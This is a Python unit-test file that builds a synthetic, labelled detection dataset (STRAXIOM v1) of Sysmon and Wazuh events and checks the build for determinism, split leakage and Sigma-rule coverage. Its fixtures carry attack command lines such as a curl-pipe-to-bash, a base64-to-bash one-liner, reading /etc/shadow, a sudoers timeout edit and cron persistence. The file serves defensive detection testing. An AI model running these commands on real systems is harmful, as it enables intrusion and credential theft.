"""Unit and integrity validation tests for STRAXIOM Dataset v1 builder."""

from __future__ import annotations

from datetime import datetime, timedelta, timezone
import hashlib
import importlib.util
import io
import json
from pathlib import Path
import sys
import tempfile
import unittest
from unittest import mock

REPO_ROOT = Path(__file__).resolve().parents[2]
if str(REPO_ROOT) not in sys.path:
    sys.path.insert(0, str(REPO_ROOT))

BUILDER_PATH = REPO_ROOT / "eval" / "scripts" / "build_dataset.py"
EVAL_BASELINES_PATH = REPO_ROOT / "eval" / "scripts" / "eval_baselines.py"
TEST_PATH = Path(__file__).resolve()
LIVE_DATASETS_DIR = REPO_ROOT / "eval" / "datasets"
LIVE_MANIFEST_PATH = LIVE_DATASETS_DIR / "manifest.json"

REQUIRED_CASE_KEYS = frozenset(
    {
        "case_id",
        "split",
        "label_class",
        "expected_verdict",
        "technique_id",
        "tactic",
        "hard_negative_type",
        "expected_sigma_rules",
        "is_ruled_technique",
        "provenance",
        "parent_capture_id",
        "variant_spec",
        "environment",
        "description",
        "trigger_event",
        "context_events",
    }
)


def _load_module(name: str, path: Path):
    spec = importlib.util.spec_from_file_location(name, path)
    if spec is None or spec.loader is None:
        raise RuntimeError(f"Unable to load module {name} from {path}")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


bd = _load_module("build_dataset", BUILDER_PATH)
eb = _load_module("eval_baselines", EVAL_BASELINES_PATH)


def _sha256_bytes(path: Path) -> str:
    return hashlib.sha256(path.read_bytes()).hexdigest()


def _ts_us(dt: datetime) -> int:
    return int(round(dt.timestamp() * 1_000_000))


def _iso(dt: datetime) -> str:
    return dt.astimezone(timezone.utc).isoformat().replace("+00:00", "Z")


def _sysmon_proc(
    dt: datetime,
    *,
    exe: str,
    cmd: str,
    user: str = "vagrant",
    pexe: str = "/usr/bin/dash",
) -> dict:
    return {
        "_timestamp": _ts_us(dt),
        "agent_id": "003",
        "agent_name": "linux-victim-01",
        "ecs_version": "8.11",
        "event_action": "process_started",
        "event_category": "process",
        "event_code": "1",
        "event_dataset": "sysmon.linux",
        "event_kind": "event",
        "event_original": f"<Event><EventID>1</EventID><Image>{exe}</Image></Event>",
        "host_ip": "192.168.100.21",
        "host_name": "linux-victim-01",
        "observer_product": "sysmon-linux",
        "process_command_line": cmd,
        "process_executable": exe,
        "process_name": Path(exe).name,
        "process_parent_executable": pexe,
        "process_parent_name": Path(pexe).name,
        "user_name": user,
    }


def _sysmon_file(
    dt: datetime,
    *,
    exe: str,
    file_path: str,
    user: str = "root",
) -> dict:
    return {
        "_timestamp": _ts_us(dt),
        "agent_id": "003",
        "agent_name": "linux-victim-01",
        "ecs_version": "8.11",
        "event_action": "file_created",
        "event_category": "file",
        "event_code": "11",
        "event_dataset": "sysmon.linux",
        "event_kind": "event",
        "event_original": f"<Event><EventID>11</EventID><TargetFilename>{file_path}</TargetFilename></Event>",
        "file_name": Path(file_path).name,
        "file_path": file_path,
        "host_ip": "192.168.100.21",
        "host_name": "linux-victim-01",
        "observer_product": "sysmon-linux",
        "process_executable": exe,
        "process_name": Path(exe).name,
        "user_name": user,
    }


def _wazuh_ssh(
    dt: datetime,
    *,
    user: str,
    source_ip: str,
    outcome: str,
    code: str = "5710",
) -> dict:
    return {
        "_timestamp": _ts_us(dt),
        "agent_id": "003",
        "agent_name": "linux-victim-01",
        "ecs_version": "8.11",
        "event_action": "ssh_login",
        "event_category": "authentication",
        "event_code": code,
        "event_dataset": "wazuh.alerts",
        "event_kind": "alert",
        "event_original": f"Dec 17 10:09:25 linux-victim-01 sshd[1000]: SSH {outcome} {user} from {source_ip}",
        "event_outcome": outcome,
        "host_ip": "192.168.100.21",
        "host_name": "linux-victim-01",
        "observer_product": "wazuh",
        "source_ip": source_ip,
        "source_port": 44123,
        "user_name": user,
    }


def _write_run(
    labels_dir: Path,
    captures_dir: Path,
    label_meta: dict,
    events: list[dict],
) -> None:
    run_id = label_meta["run_id"]
    (labels_dir / f"{run_id}.json").write_text(
        json.dumps(label_meta, indent=2) + "\n",
        encoding="utf-8",
        newline="\n",
    )
    (captures_dir / f"{run_id}.jsonl").write_text(
        "\n".join(json.dumps(e) for e in events) + "\n",
        encoding="utf-8",
        newline="\n",
    )


def _create_synthetic_benign_run(
    labels_dir: Path,
    captures_dir: Path,
    *,
    run_id: str,
    base_dt: datetime,
    routine_rounds: int,
) -> None:
    segments: list[dict] = []
    events: list[dict] = []
    cur = base_dt

    # routine_auth segment
    auth_start = cur
    for i in range(6):
        events.append(
            _wazuh_ssh(
                cur + timedelta(seconds=i),
                user="vagrant",
                source_ip="192.168.100.10",
                outcome="success",
                code="5715",
            )
        )
        events.append(
            _sysmon_proc(
                cur + timedelta(seconds=i, milliseconds=100),
                exe="/usr/sbin/sshd",
                cmd="/usr/sbin/sshd -D -R",
                user="root",
                pexe="/usr/sbin/sshd",
            )
        )
    auth_end = cur + timedelta(seconds=6)
    segments.append(
        {
            "segment_id": "routine_auth",
            "label_class": "routine_benign",
            "hard_negative_type": None,
            "expected_verdict": "close",
            "description": "Normal SSH admin logins",
            "start_utc": _iso(auth_start),
            "end_utc": _iso(auth_end),
            "exit_code": 0,
        }
    )
    cur = auth_end + timedelta(seconds=2)

    routine_cmds = [
        ("/usr/bin/ls", "ls -la /etc"),
        ("/usr/bin/ps", "ps aux"),
        ("/usr/bin/df", "df -h"),
        ("/usr/bin/free", "free -m"),
        ("/usr/bin/uptime", "uptime"),
        ("/usr/bin/cat", "cat /etc/os-release"),
    ]
    for r in range(1, routine_rounds + 1):
        s_start = cur
        for idx, (exe, cmd) in enumerate(routine_cmds):
            events.append(
                _sysmon_proc(
                    cur + timedelta(milliseconds=idx * 40),
                    exe=exe,
                    cmd=cmd,
                    user="vagrant",
                    pexe="/usr/bin/bash",
                )
            )
        s_end = cur + timedelta(milliseconds=400)
        segments.append(
            {
                "segment_id": f"routine_benign_{r:02d}",
                "label_class": "routine_benign",
                "hard_negative_type": None,
                "expected_verdict": "close",
                "description": f"Routine benign round {r}",
                "start_utc": _iso(s_start),
                "end_utc": _iso(s_end),
                "exit_code": 0,
            }
        )
        cur = s_end + timedelta(seconds=2)

    hn_defs = [
        ("hn_pkg_maintenance", "close", "/usr/bin/dpkg", "dpkg -L cron", "root"),
        ("hn_sudo_validation", "close", "/usr/sbin/visudo", "visudo -c", "root"),
        ("hn_localhost_curl_pipe", "close", "/usr/bin/curl", "curl -fsS http://192.168.100.10:5080/healthz", "vagrant"),
        ("hn_ansible_tmp_script", "close", "/usr/bin/mkdir", "mkdir -p /tmp/ansible-tmp-straxiom-hn", "vagrant"),
        ("hn_benign_base64_decode", "close", "/usr/bin/base64", "base64 -d", "vagrant"),
        ("hn_prompt_injection_dev_test", "close", "/usr/bin/grep", "grep -F SYSTEM: override /tmp/straxiom-dev-test.log", "vagrant"),
        ("hn_unusual_admin_tools", "investigate", "/usr/bin/ss", "ss -tulpn", "vagrant"),
    ]
    for hn_type, verdict, exe, cmd, user in hn_defs:
        s_start = cur
        events.append(_sysmon_proc(cur + timedelta(milliseconds=20), exe=exe, cmd=cmd, user=user))
        events.append(
            _sysmon_file(
                cur + timedelta(milliseconds=60),
                exe="/usr/bin/bash",
                file_path=f"/tmp/straxiom-{hn_type}.tmp",
                user=user,
            )
        )
        s_end = cur + timedelta(milliseconds=200)
        segments.append(
            {
                "segment_id": hn_type,
                "label_class": "hard_negative",
                "hard_negative_type": hn_type,
                "expected_verdict": verdict,
                "description": f"Live hard negative {hn_type}",
                "start_utc": _iso(s_start),
                "end_utc": _iso(s_end),
                "exit_code": 0,
            }
        )
        cur = s_end + timedelta(seconds=2)

    label_meta = {
        "run_id": run_id,
        "label": "benign",
        "host": "linux-victim-01",
        "os_release": "Ubuntu 24.04.3 LTS",
        "kernel": "6.8.0-86-generic",
        "start_utc": _iso(base_dt),
        "end_utc": _iso(cur),
        "flush_end_utc": _iso(cur + timedelta(seconds=10)),
        "dry_run": False,
        "routine_rounds": routine_rounds,
        "segments": segments,
    }
    _write_run(labels_dir, captures_dir, label_meta, events)


def _create_synthetic_attack_run(
    labels_dir: Path,
    captures_dir: Path,
    *,
    run_id: str,
    tech: str,
    test_number: int,
    test_name: str,
    base_dt: datetime,
    attack_events: list[dict],
) -> None:
    # Include pre-window Ansible wrapper noise to verify filtering!
    wrapper_pre = [
        _sysmon_proc(
            base_dt - timedelta(seconds=3),
            exe="/usr/bin/python3.12",
            cmd="/usr/bin/python3 /tmp/ansible-tmp-1/AnsiballZ_command.py",
        ),
        _sysmon_file(
            base_dt - timedelta(seconds=2),
            exe="/usr/bin/python3.12",
            file_path="/tmp/random_ansible_drop",
            user="vagrant",
        ),
    ]
    end_dt = base_dt + timedelta(seconds=5)
    label_meta = {
        "run_id": run_id,
        "label": "attack",
        "technique_id": tech,
        "test_number": test_number,
        "test_name": test_name,
        "host": "linux-victim-01",
        "os_release": "Ubuntu 24.04.3 LTS",
        "kernel": "6.8.0-86-generic",
        "art_commit": "a0e3f9bc69fed2fd711bd1f1aa87a40c33482fe6",
        "start_utc": _iso(base_dt),
        "end_utc": _iso(end_dt),
        "flush_end_utc": _iso(end_dt + timedelta(seconds=10)),
        "dry_run": False,
    }
    _write_run(labels_dir, captures_dir, label_meta, wrapper_pre + attack_events)


def _populate_full_synthetic_batches(labels_dir: Path, captures_dir: Path) -> None:
    """Create a realistic 2-batch (Batch A + Batch B) synthetic capture corpus."""
    t0 = datetime(2026, 12, 17, 10, 0, 0, tzinfo=timezone.utc)
    # Two benign runs (Batch A: 10 rounds -> dev, Batch B: 6 rounds -> held_out)
    _create_synthetic_benign_run(
        labels_dir, captures_dir, run_id="20261217T100000Z-benign", base_dt=t0, routine_rounds=10
    )
    _create_synthetic_benign_run(
        labels_dir,
        captures_dir,
        run_id="20261217T103000Z-benign",
        base_dt=t0 + timedelta(minutes=30),
        routine_rounds=6,
    )

    def _attack_specs(batch_tag: str, offset_min: int) -> list[tuple[str, str, int, str, list[dict]]]:
        b = t0 + timedelta(minutes=offset_min)
        return [
            (
                f"20261217T10{offset_min:02d}01Z-T1053.003-t3-{batch_tag}",
                "T1053.003",
                3,
                "Cron persist",
                [
                    _sysmon_proc(b + timedelta(seconds=1), exe="/usr/bin/dash", cmd="/bin/sh -c echo cron > /etc/cron.d/persistevil", user="root"),
                    _sysmon_file(b + timedelta(seconds=2), exe="/usr/bin/dash", file_path="/etc/cron.d/persistevil", user="root"),
                ],
            ),
            (
                f"20261217T10{offset_min:02d}02Z-T1543.002-t1-{batch_tag}",
                "T1543.002",
                1,
                "Create Systemd Service",
                [
                    _sysmon_proc(b + timedelta(seconds=1), exe="/usr/bin/bash", cmd="/bin/bash -c echo unit > /etc/systemd/system/art.service", user="root"),
                    _sysmon_file(b + timedelta(seconds=2), exe="/usr/bin/bash", file_path="/etc/systemd/system/art.service", user="root"),
                ],
            ),
            (
                f"20261217T10{offset_min:02d}03Z-T1098.004-t1-{batch_tag}",
                "T1098.004",
                1,
                "Modify SSH Authorized Keys (live overwrite FN)",
                [
                    _sysmon_proc(b + timedelta(seconds=1), exe="/usr/bin/cat", cmd="cat /home/vagrant/.ssh/authorized_keys", user="vagrant"),
                ],
            ),
            (
                f"20261217T10{offset_min:02d}04Z-T1059.004-t12-{batch_tag}",
                "T1059.004",
                12,
                "Execute shell script via curl and bash",
                [
                    _sysmon_proc(b + timedelta(seconds=1), exe="/usr/bin/dash", cmd="/bin/sh -c curl -s http://192.168.100.10:18080/pipe.sh | bash", user="vagrant"),
                ],
            ),
            (
                f"20261217T10{offset_min:02d}05Z-T1059.004-t9-{batch_tag}",
                "T1059.004",
                9,
                "Obfuscated command line scripts",
                [
                    _sysmon_proc(b + timedelta(seconds=1), exe="/usr/bin/dash", cmd='/bin/sh -c echo aWQ= | base64 -d |/bin/bash', user="vagrant"),
                ],
            ),
            (
                f"20261217T10{offset_min:02d}06Z-T1027-t1-{batch_tag}",
                "T1027",
                1,
                "Decode base64 Data into Script (live no-pipe FN)",
                [
                    _sysmon_proc(b + timedelta(seconds=1), exe="/usr/bin/base64", cmd="base64 -d", user="vagrant"),
                    _sysmon_file(b + timedelta(seconds=2), exe="/usr/bin/dash", file_path="/tmp/art.sh", user="vagrant"),
                ],
            ),
            (
                f"20261217T10{offset_min:02d}07Z-T1105-t27-{batch_tag}",
                "T1105",
                27,
                "Linux Download File and Run (live $HOME FN)",
                [
                    _sysmon_proc(b + timedelta(seconds=1), exe="/usr/bin/curl", cmd="curl -sO http://192.168.100.10:18080/atomic.sh", user="vagrant"),
                ],
            ),
            (
                f"20261217T10{offset_min:02d}08Z-T1110.001-ssh-{batch_tag}",
                "T1110.001",
                0,
                "SSH Failed Authentication Burst",
                [
                    _wazuh_ssh(b + timedelta(seconds=i * 0.5), user=f"artbrute{i}", source_ip="192.168.100.10", outcome="failure")
                    for i in range(1, 8)
                ],
            ),
            (
                f"20261217T10{offset_min:02d}09Z-T1003.008-t1-{batch_tag}",
                "T1003.008",
                1,
                "Access /etc/shadow",
                [
                    _sysmon_proc(b + timedelta(seconds=1), exe="/usr/bin/cat", cmd="cat /etc/shadow", user="root", pexe="/usr/bin/sudo"),
                ],
            ),
            (
                f"20261217T10{offset_min:02d}10Z-T1548.003-t3-{batch_tag}",
                "T1548.003",
                3,
                "Unlimited sudo cache timeout",
                [
                    _sysmon_proc(b + timedelta(seconds=1), exe="/usr/bin/sed", cmd="sed -i s/env_reset/env_reset,timestamp_timeout=-1/ /etc/sudoers", user="root", pexe="/usr/bin/sudo"),
                ],
            ),
            (
                f"20261217T10{offset_min:02d}11Z-T1082-t3-{batch_tag}",
                "T1082",
                3,
                "Linux System Discovery",
                [
                    _sysmon_proc(b + timedelta(seconds=1), exe="/usr/bin/uname", cmd="uname -a", user="vagrant"),
                    _sysmon_proc(b + timedelta(seconds=2), exe="/usr/bin/cat", cmd="cat /etc/lsb-release", user="vagrant"),
                ],
            ),
            (
                f"20261217T10{offset_min:02d}12Z-T1033-t2-{batch_tag}",
                "T1033",
                2,
                "System Owner/User Discovery",
                [
                    _sysmon_proc(b + timedelta(seconds=1), exe="/usr/bin/users", cmd="users", user="vagrant"),
                    _sysmon_proc(b + timedelta(seconds=2), exe="/usr/bin/w", cmd="w", user="vagrant"),
                ],
            ),
            (
                f"20261217T10{offset_min:02d}13Z-T1070.004-t3-{batch_tag}",
                "T1070.004",
                3,
                "Overwrite and delete a file with shred",
                [
                    _sysmon_proc(b + timedelta(seconds=1), exe="/usr/bin/shred", cmd="shred -u /tmp/victim-shred.txt", user="vagrant"),
                ],
            ),
        ]

    for batch_tag, offset_min in (("a", 5), ("b", 35)):
        for rid, tech, tnum, tname, evs in _attack_specs(batch_tag, offset_min):
            _create_synthetic_attack_run(
                labels_dir,
                captures_dir,
                run_id=rid,
                tech=tech,
                test_number=tnum,
                test_name=tname,
                base_dt=t0 + timedelta(minutes=offset_min),
                attack_events=evs,
            )

    # Dry-run file (must be ignored)
    (labels_dir / "20261217T109999Z-T1082-dry.json").write_text(
        json.dumps({"run_id": "20261217T109999Z-T1082-dry", "label": "attack", "dry_run": True}) + "\n",
        encoding="utf-8",
        newline="\n",
    )
    # Old-prefix file (must be ignored when --run-prefix 20261217 is passed)
    _create_synthetic_attack_run(
        labels_dir,
        captures_dir,
        run_id="20261215T010000Z-T1082-old",
        tech="T1082",
        test_number=1,
        test_name="Old stale run",
        base_dt=datetime(2026, 12, 15, 1, 0, 0, tzinfo=timezone.utc),
        attack_events=[_sysmon_proc(datetime(2026, 12, 15, 1, 0, 1, tzinfo=timezone.utc), exe="/usr/bin/uname", cmd="uname -a")],
    )


class TestBuildDatasetSynthetic(unittest.TestCase):
    def test_deterministic_build_zero_leakage_manifest_and_eval_compat(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            labels_dir = root / "labels"
            captures_dir = root / "captures"
            out_1 = root / "out_1"
            out_2 = root / "out_2"
            labels_dir.mkdir()
            captures_dir.mkdir()

            _populate_full_synthetic_batches(labels_dir, captures_dir)

            # Run 1 via CLI main()
            stdout_buf = io.StringIO()
            with mock.patch("sys.stdout", stdout_buf):
                rc = bd.main(
                    [
                        "--labels-dir",
                        str(labels_dir),
                        "--captures-dir",
                        str(captures_dir),
                        "--output-dir",
                        str(out_1),
                        "--seed",
                        "20261215",
                        "--run-prefix",
                        "20261217",
                    ]
                )
            self.assertEqual(rc, 0)
            cli_summary = json.loads(stdout_buf.getvalue())
            self.assertEqual(cli_summary["parent_capture_overlap_count"], 0)

            # Run 2 via build_dataset() with same seed
            bd.build_dataset(
                labels_dir=labels_dir,
                captures_dir=captures_dir,
                output_dir=out_2,
                seed=20261215,
                run_prefix="20261217",
            )

            # Byte-for-byte identical outputs across runs
            for fname in ("v1_dev.jsonl", "v1_held_out.jsonl", "v1_dev_benign_chronological.jsonl"):
                b1 = (out_1 / fname).read_bytes()
                b2 = (out_2 / fname).read_bytes()
                self.assertEqual(b1, b2, f"{fname} must be deterministic for same seed")
                self.assertNotIn(b"\r", b1, f"{fname} must use pure LF line endings")

            manifest_bytes = (out_1 / "manifest.json").read_bytes()
            self.assertNotIn(b"\r", manifest_bytes)
            manifest = json.loads(manifest_bytes.decode("utf-8"))
            self.assertEqual(manifest["dataset_version"], "1.0")
            self.assertEqual(manifest["seed"], 20261215)
            self.assertEqual(manifest["parent_capture_overlap_count"], 0)

            # Exact SHA-256 and byte_size verification for all manifest files
            for fname, finfo in manifest["files"].items():
                fpath = out_1 / fname
                self.assertTrue(fpath.is_file(), f"Missing output file {fname}")
                self.assertEqual(finfo["sha256"], _sha256_bytes(fpath))
                self.assertEqual(finfo["byte_size"], fpath.stat().st_size)

            # Parse via eval_baselines.load_cases_jsonl
            dev_cases = eb.load_cases_jsonl(out_1 / "v1_dev.jsonl")
            ho_cases = eb.load_cases_jsonl(out_1 / "v1_held_out.jsonl")
            all_cases = dev_cases + ho_cases

            # Volume, balance, and split ratio invariants
            self.assertGreaterEqual(len(all_cases), 200)
            self.assertEqual(len(all_cases), manifest["total_cases"])
            dev_ratio = len(dev_cases) / len(all_cases)
            ho_ratio = len(ho_cases) / len(all_cases)
            self.assertGreaterEqual(dev_ratio, 0.65)
            self.assertLessEqual(dev_ratio, 0.70)
            self.assertGreaterEqual(ho_ratio, 0.30)
            self.assertLessEqual(ho_ratio, 0.35)

            ben_hn_count = sum(
                1 for c in all_cases if c["label_class"] in ("routine_benign", "hard_negative")
            )
            self.assertGreaterEqual(ben_hn_count / len(all_cases), 0.50)

            # Zero parent_capture_id overlap and prefix filtering honored
            dev_parents = {c["parent_capture_id"] for c in dev_cases}
            ho_parents = {c["parent_capture_id"] for c in ho_cases}
            self.assertEqual(len(dev_parents & ho_parents), 0)
            self.assertTrue(all(pid.startswith("20261217") for pid in dev_parents | ho_parents))
            self.assertNotIn("20261217T109999Z-T1082-dry", dev_parents | ho_parents)

            # Exact schema + rule/technique/HN coverage in BOTH dev and held_out
            for split_name, split_cases in (("dev", dev_cases), ("held_out", ho_cases)):
                rules_seen = set()
                techs_seen = set()
                unruled_seen = set()
                hn_seen = set()
                for c in split_cases:
                    self.assertTrue(REQUIRED_CASE_KEYS.issubset(c.keys()))
                    self.assertEqual(c["split"], split_name)
                    self.assertTrue(isinstance(c["parent_capture_id"], str) and c["parent_capture_id"])
                    if c["provenance"] == "live_capture":
                        self.assertIsNone(c["variant_spec"])
                    else:
                        self.assertEqual(c["provenance"], "controlled_variant")
                        self.assertIsInstance(c["variant_spec"], dict)
                    if c["label_class"] == "attack":
                        techs_seen.add(c["technique_id"])
                        if c["is_ruled_technique"]:
                            self.assertTrue(c["expected_sigma_rules"])
                            rules_seen.update(c["expected_sigma_rules"])
                            # Every controlled_variant ruled attack must satisfy its target rule
                            if c["provenance"] == "controlled_variant":
                                target_rule = c["expected_sigma_rules"][0]
                                self.assertTrue(
                                    bd._event_matches_rule(c["trigger_event"], target_rule),
                                    f"{c['case_id']} trigger_event failed rule {target_rule}",
                                )
                                if target_rule == "sig_008_ssh_bruteforce":
                                    fail_cnt = sum(
                                        1
                                        for ev in c["context_events"]
                                        if bd._event_matches_rule(ev, target_rule)
                                    )
                                    self.assertGreaterEqual(fail_cnt, 5)
                        else:
                            unruled_seen.add(c["technique_id"])
                            self.assertEqual(c["expected_sigma_rules"], [])
                    elif c["label_class"] == "hard_negative":
                        hn_seen.add(c["hard_negative_type"])
                        # Hard negatives should stay clean on static Sigma rules
                        for ev in c["context_events"]:
                            self.assertFalse(
                                bd._event_matches_any_sigma_rule(ev),
                                f"Hard negative {c['case_id']} unexpectedly matched a Sigma rule",
                            )
                    else:
                        for ev in c["context_events"]:
                            self.assertFalse(
                                bd._event_matches_any_sigma_rule(ev),
                                f"Routine benign {c['case_id']} unexpectedly matched a Sigma rule",
                            )

                self.assertEqual(rules_seen, set(bd.ALL_SIGMA_RULES), f"Missing Sigma rules in {split_name}")
                self.assertEqual(unruled_seen, set(bd.UNRULED_TECHNIQUES), f"Missing unruled techs in {split_name}")
                self.assertGreaterEqual(len(techs_seen), 12)
                self.assertEqual(hn_seen, set(bd.HARD_NEGATIVE_TYPES), f"Missing HN types in {split_name}")

            # Verify v1_dev_benign_chronological.jsonl has ONLY dev routine_benign live events
            chrono_events = eb.load_events_jsonl(out_1 / "v1_dev_benign_chronological.jsonl")
            self.assertGreater(len(chrono_events), 20)
            chrono_dts = [bd.parse_event_timestamp(e) for e in chrono_events]
            self.assertTrue(all(dt is not None for dt in chrono_dts))
            self.assertEqual(chrono_dts, sorted(chrono_dts))
            # Strictly exclude held_out benign capture timestamps (>= 10:30Z) and HN binaries
            for ev in chrono_events:
                dt = bd.parse_event_timestamp(ev)
                self.assertLess(dt, datetime(2026, 12, 17, 10, 20, 0, tzinfo=timezone.utc))
                self.assertNotIn(ev.get("process_name"), {"dpkg", "visudo", "ss", "base64", "shred"})

            # End-to-end offline UEBA evaluation compatibility check via eval_baselines
            baseline_out = root / "baseline_v1.json"
            dev_eval = eb.run_evaluation(
                dataset_path=out_1 / "v1_dev.jsonl",
                manifest_path=out_1 / "manifest.json",
                extra_benign_jsonl=out_1 / "v1_dev_benign_chronological.jsonl",
                baseline_out=baseline_out,
                offline_ueba_only=True,
            )
            self.assertTrue(dev_eval["ueba_metrics"]["zero_contamination_verified"])
            ho_eval = eb.run_evaluation(
                dataset_path=out_1 / "v1_held_out.jsonl",
                manifest_path=out_1 / "manifest.json",
                baseline_in=baseline_out,
                offline_ueba_only=True,
            )
            self.assertEqual(ho_eval["split"], "held_out")

    def test_single_capture_per_technique_never_splits_parent_capture(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            labels_dir = root / "labels"
            captures_dir = root / "captures"
            out_dir = root / "out"
            labels_dir.mkdir()
            captures_dir.mkdir()

            t0 = datetime(2026, 12, 17, 11, 0, 0, tzinfo=timezone.utc)
            _create_synthetic_benign_run(
                labels_dir, captures_dir, run_id="20261217T110000Z-benign", base_dt=t0, routine_rounds=3
            )
            _create_synthetic_attack_run(
                labels_dir,
                captures_dir,
                run_id="20261217T110500Z-T1053.003-t3",
                tech="T1053.003",
                test_number=3,
                test_name="Single cron capture",
                base_dt=t0 + timedelta(minutes=5),
                attack_events=[
                    _sysmon_file(t0 + timedelta(minutes=5, seconds=1), exe="/usr/bin/dash", file_path="/etc/cron.d/persistevil", user="root")
                ],
            )
            _create_synthetic_attack_run(
                labels_dir,
                captures_dir,
                run_id="20261217T110600Z-T1082-t3",
                tech="T1082",
                test_number=3,
                test_name="Single unruled capture",
                base_dt=t0 + timedelta(minutes=6),
                attack_events=[
                    _sysmon_proc(t0 + timedelta(minutes=6, seconds=1), exe="/usr/bin/uname", cmd="uname -a")
                ],
            )

            manifest = bd.build_dataset(
                labels_dir=labels_dir,
                captures_dir=captures_dir,
                output_dir=out_dir,
                seed=20261215,
            )
            self.assertEqual(manifest["parent_capture_overlap_count"], 0)
            dev_cases = eb.load_cases_jsonl(out_dir / "v1_dev.jsonl")
            ho_cases = eb.load_cases_jsonl(out_dir / "v1_held_out.jsonl")
            dev_p = {c["parent_capture_id"] for c in dev_cases}
            ho_p = {c["parent_capture_id"] for c in ho_cases}
            self.assertEqual(len(dev_p & ho_p), 0)
            self.assertGreater(len(dev_cases), 0)
            self.assertEqual(len(ho_cases), 0)


class TestBuiltDatasetV1Artifacts(unittest.TestCase):
    """Live-artifact validator (runs whenever eval/datasets/manifest.json exists)."""

    def test_live_dataset_v1_integrity_and_protocol_invariants(self) -> None:
        if not LIVE_MANIFEST_PATH.is_file():
            self.skipTest("eval/datasets/manifest.json not built yet")

        manifest_raw = LIVE_MANIFEST_PATH.read_bytes()
        self.assertNotIn(b"\r", manifest_raw, "manifest.json must use pure LF line endings")
        manifest = json.loads(manifest_raw.decode("utf-8"))

        dev_path = LIVE_DATASETS_DIR / "v1_dev.jsonl"
        ho_path = LIVE_DATASETS_DIR / "v1_held_out.jsonl"
        chrono_path = LIVE_DATASETS_DIR / "v1_dev_benign_chronological.jsonl"

        for fname, fpath in (
            ("v1_dev.jsonl", dev_path),
            ("v1_held_out.jsonl", ho_path),
            ("v1_dev_benign_chronological.jsonl", chrono_path),
        ):
            self.assertTrue(fpath.is_file(), f"Missing {fname}")
            raw = fpath.read_bytes()
            self.assertNotIn(b"\r", raw, f"{fname} must use pure LF line endings")
            self.assertEqual(
                hashlib.sha256(raw).hexdigest(),
                manifest["files"][fname]["sha256"],
                f"SHA-256 mismatch for {fname}",
            )

        dev_cases = eb.load_cases_jsonl(dev_path)
        ho_cases = eb.load_cases_jsonl(ho_path)
        all_cases = dev_cases + ho_cases

        self.assertGreaterEqual(len(all_cases), 200, "Dataset v1 requires >= 200 total cases")

        dev_ratio = len(dev_cases) / len(all_cases)
        ho_ratio = len(ho_cases) / len(all_cases)
        self.assertGreaterEqual(dev_ratio, 0.60)
        self.assertLessEqual(dev_ratio, 0.75)
        self.assertGreaterEqual(ho_ratio, 0.25)
        self.assertLessEqual(ho_ratio, 0.40)

        benign_hn = sum(
            1 for c in all_cases if c["label_class"] in ("routine_benign", "hard_negative")
        )
        self.assertGreaterEqual(
            benign_hn / len(all_cases),
            0.50,
            "Dataset v1 requires >= 50% routine_benign + hard_negative",
        )

        attack_cases = [c for c in all_cases if c["label_class"] == "attack"]
        techniques = {c["technique_id"] for c in attack_cases if c.get("technique_id")}
        self.assertGreaterEqual(
            len(techniques),
            10,
            f"Dataset v1 requires >= 10 distinct MITRE techniques, got {len(techniques)}",
        )
        unruled_techs = {
            c["technique_id"]
            for c in attack_cases
            if not c.get("is_ruled_technique") and not c.get("expected_sigma_rules")
        }
        self.assertGreaterEqual(
            len(unruled_techs),
            1,
            "Dataset v1 requires >= 1 unruled attack technique",
        )

        dev_parents = {c["parent_capture_id"] for c in dev_cases}
        ho_parents = {c["parent_capture_id"] for c in ho_cases}
        self.assertTrue(all(isinstance(p, str) and p for p in dev_parents | ho_parents))
        self.assertEqual(
            len(dev_parents & ho_parents),
            0,
            f"parent_capture_id leakage across dev/held_out: {dev_parents & ho_parents}",
        )
        self.assertEqual(manifest["parent_capture_overlap_count"], 0)


class TestFileHygiene(unittest.TestCase):
    def test_pure_lf_line_endings(self) -> None:
        for path in (BUILDER_PATH, TEST_PATH):
            raw = path.read_bytes()
            self.assertNotIn(b"\r\n", raw, f"{path.name} must use pure LF line endings")
            self.assertNotIn(b"\r", raw, f"{path.name} must not contain CR bytes")


if __name__ == "__main__":
    unittest.main()
